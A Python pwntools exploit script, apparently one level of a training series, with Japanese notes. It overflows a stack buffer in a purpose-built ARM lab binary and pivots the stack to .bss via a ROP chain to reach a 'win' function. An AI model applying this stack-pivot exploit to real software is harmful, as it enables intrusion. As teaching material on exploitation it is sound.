"""フレームを壊して sp を移す（ピボット・Lv16）。aarch64 Lv16 / x64 Lv16 と対。

題材 `hello_armhf_pivot` は 2 回入力を読む:

  1. `read(0, g_stage, 4096)` … **.bss の大きな領域**に 2 段目のチェーンを置ける
     （No PIE なのでアドレスが固定）
  2. `read(0, buf, 512)` … `char buf[256]` を溢れさせ、保存 `lr` を奪う

奪った `lr` を「sp を r0 に移すガジェット」に向ければ、続きのチェーンは .bss 側で動く。
1 回の溢れだけではスタックしか書けず、qemu のゲストスタックは `/proc/<pid>/maps` に
出ないので狙い撃ちできない。だから「書ける場所を .bss に用意する」題材にしてある。

**実測で踏んだこと**

  * `read` 版の戻り先オフセットは **264**（`scanf` 版は 260）。直接 `win` を置くと通る
  * スタック側を `scanf("%s")` で送ると、ガジェットのアドレスが `0x10608` / `0x1060c` に
    なったときに **0x08 / 0x0c（空白）で切れる**。両方 `read(2)` にした
  * **`g_stage` を 256 バイトにすると落ちる**。ピボット先で動的リンカ（`_dl_fixup`）が
    **下方向に**作業領域を使い、`0x2fffc`（未マップ）を踏んで SIGSEGV。4KB にして
    チェーンを `g_stage + 0xF00` に置いたら通った
"""
from pwn import ELF, p32, flat

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(16).encode()
BIN = "hello_armhf_pivot"
OFF_PC = 264              # read 版の保存 lr
CHAIN_OFF = 0xF00         # 2段目のチェーンを g_stage のどこに置くか


def _ws(data: bytes) -> bool:
    return any(b in (9, 10, 11, 12, 13, 32) for b in data)


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    sym = {n: elf.symbols[n] for n in
           ("win", "g_stage", "armhf_pop_r0", "armhf_pivot")}
    log.info("ガジェット: " + " ".join(f"{k}={v:#x}" for k, v in sym.items()))

    # 2段目のチェーン: armhf_pivot が `pop {r4, r5, r6, r7, pc}` する
    stage_chain = flat_arch(p32(0), p32(0), p32(0), p32(0), p32(sym["win"]))
    stage = (b"\x00" * CHAIN_OFF + stage_chain).ljust(4096, b"\x00")

    # 1段目: 保存 lr を「r0 に g_stage+CHAIN_OFF を入れる」→「sp を移す」
    stack = flat_arch(b"A" * OFF_PC,
                 p32(sym["armhf_pop_r0"]), p32(sym["g_stage"] + CHAIN_OFF),
                 p32(sym["armhf_pivot"]))
    if _ws(stack):
        log.failure("スタック側のペイロードに空白バイトが入っている（read 版なので本来は不要）")
        return False

    for attempt in range(1, 4):
        io = spawn(BIN)
        io.send(stage)               # 1回目: .bss に 2 段目
        io.send(stack)               # 2回目: スタックを溢れさせて sp を移す
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if MARKER in out:
            log.success(f"sp を .bss（{sym['g_stage'] + CHAIN_OFF:#x}）へ移して win に到達（{attempt} 回目）")
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目: rc={rc}")

    log.failure("ピボットが通らなかった")
    return False
